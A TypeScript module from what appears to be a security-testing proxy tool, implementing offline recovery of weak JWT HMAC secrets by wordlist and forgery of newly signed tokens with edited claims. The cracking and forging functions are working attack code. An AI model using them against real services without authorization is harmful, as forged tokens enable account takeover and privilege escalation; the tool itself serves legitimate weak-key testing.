/**
 * Offline JWT weak-secret recovery and forgery — Rummage's headline check.
 *
 * Everything here is pure and offline: we take a JWT the proxy already saw and
 * test it against a list of known/guessable signing secrets by RECOMPUTING the
 * HMAC ourselves (see `./crypto`). Nothing is sent. If a secret matches we can
 * mint a new, validly-signed token — proof the key is trivially forgeable.
 *
 * Signature formats reimplemented from the public JWS spec (RFC 7515), not
 * copied from any GPL/AGPL project. Covers the whole HMAC family: HS256/384/512.
 */
import { base64urlDecode, base64urlEncode, utf8Bytes } from "./crypto/bytes";
import { hmacSha256 } from "./crypto/sha256";
import { hmacSha384, hmacSha512 } from "./crypto/sha512";

/** HMAC JWS algorithms we can recompute (and therefore crack/forge) offline. */
const HMAC_ALGS: Record<
  string,
  (k: readonly number[], m: readonly number[]) => number[]
> = {
  HS256: hmacSha256,
  HS384: hmacSha384,
  HS512: hmacSha512,
};

export interface JwtParts {
  alg: string;
  header: Record<string, unknown>;
  payload: Record<string, unknown>;
  /** The exact `header.payload` string that was signed. */
  signingInput: string;
  /** The token's own signature segment (base64url). */
  signature: string;
}

function parseJsonObject(seg: string): Record<string, unknown> | undefined {
  const bytes = base64urlDecode(seg);
  if (bytes === undefined) return undefined;
  let text = "";
  for (const b of bytes) text += String.fromCharCode(b);
  try {
    const v: unknown = JSON.parse(decodeUtf8(text));
    if (v !== null && typeof v === "object" && !Array.isArray(v)) {
      return v as Record<string, unknown>;
    }
  } catch {
    /* not JSON */
  }
  return undefined;
}

/** Minimal Latin1→UTF-8 text assembly for JSON.parse (headers/claims are ASCII-ish). */
function decodeUtf8(latin1: string): string {
  try {
    return decodeURIComponent(
      latin1
        .split("")
        .map((c) => `%${c.charCodeAt(0).toString(16).padStart(2, "0")}`)
        .join(""),
    );
  } catch {
    return latin1;
  }
}

/** Parse a compact JWS. `undefined` if it is not a well-formed 3-part token. */
export function parseJwt(token: string): JwtParts | undefined {
  const parts = token.split(".");
  if (parts.length !== 3) return undefined;
  const [h, p, sig] = parts as [string, string, string];
  if (sig === "") return undefined;
  const header = parseJsonObject(h);
  const payload = parseJsonObject(p);
  if (header === undefined || payload === undefined) return undefined;
  const alg = typeof header["alg"] === "string" ? header["alg"] : "";
  return { alg, header, payload, signingInput: `${h}.${p}`, signature: sig };
}

/** HMAC-JWS signature (base64url) of a signing input under `secret` for `alg`. */
export function hsSignature(
  alg: string,
  signingInput: string,
  secret: string,
): string | undefined {
  const mac = HMAC_ALGS[alg];
  if (mac === undefined) return undefined;
  return base64urlEncode(mac(utf8Bytes(secret), utf8Bytes(signingInput)));
}

/** HS256 signature (base64url) of a signing input under `secret`. */
export function hs256Signature(signingInput: string, secret: string): string {
  return hsSignature("HS256", signingInput, secret)!;
}

/** True if `token` is an HMAC-signed JWT whose alg we can crack (HS256/384/512). */
export function isCrackableJwt(token: string): boolean {
  const j = parseJwt(token);
  return j !== undefined && j.alg in HMAC_ALGS;
}

/**
 * Try each secret against the token's HMAC signature (HS256/384/512). Returns
 * the first secret that reproduces the signature, or `undefined`. Offline; no
 * early-exit timing concern (we are the attacker's side, verifying our capture).
 */
export function crackJwtHs(
  token: string,
  secrets: Iterable<string>,
): string | undefined {
  const j = parseJwt(token);
  if (j === undefined || !(j.alg in HMAC_ALGS)) return undefined;
  for (const secret of secrets) {
    if (hsSignature(j.alg, j.signingInput, secret) === j.signature)
      return secret;
  }
  return undefined;
}

/**
 * Mint a new token signed with `secret`, optionally overriding claims. Keeps the
 * token's own HMAC alg (HS256/384/512) so the forgery matches the target. Returns
 * the compact token, or `undefined` if the alg isn't an HMAC we support.
 */
export function forgeJwtHs(
  token: string,
  secret: string,
  claimEdits: Record<string, unknown> = {},
): string | undefined {
  const j = parseJwt(token);
  if (j === undefined || !(j.alg in HMAC_ALGS)) return undefined;
  const header = { ...j.header, alg: j.alg, typ: j.header["typ"] ?? "JWT" };
  const payload = { ...j.payload, ...claimEdits };
  const h = base64urlEncode(utf8Bytes(JSON.stringify(header)));
  const p = base64urlEncode(utf8Bytes(JSON.stringify(payload)));
  const signingInput = `${h}.${p}`;
  return `${signingInput}.${hsSignature(j.alg, signingInput, secret)!}`;
}
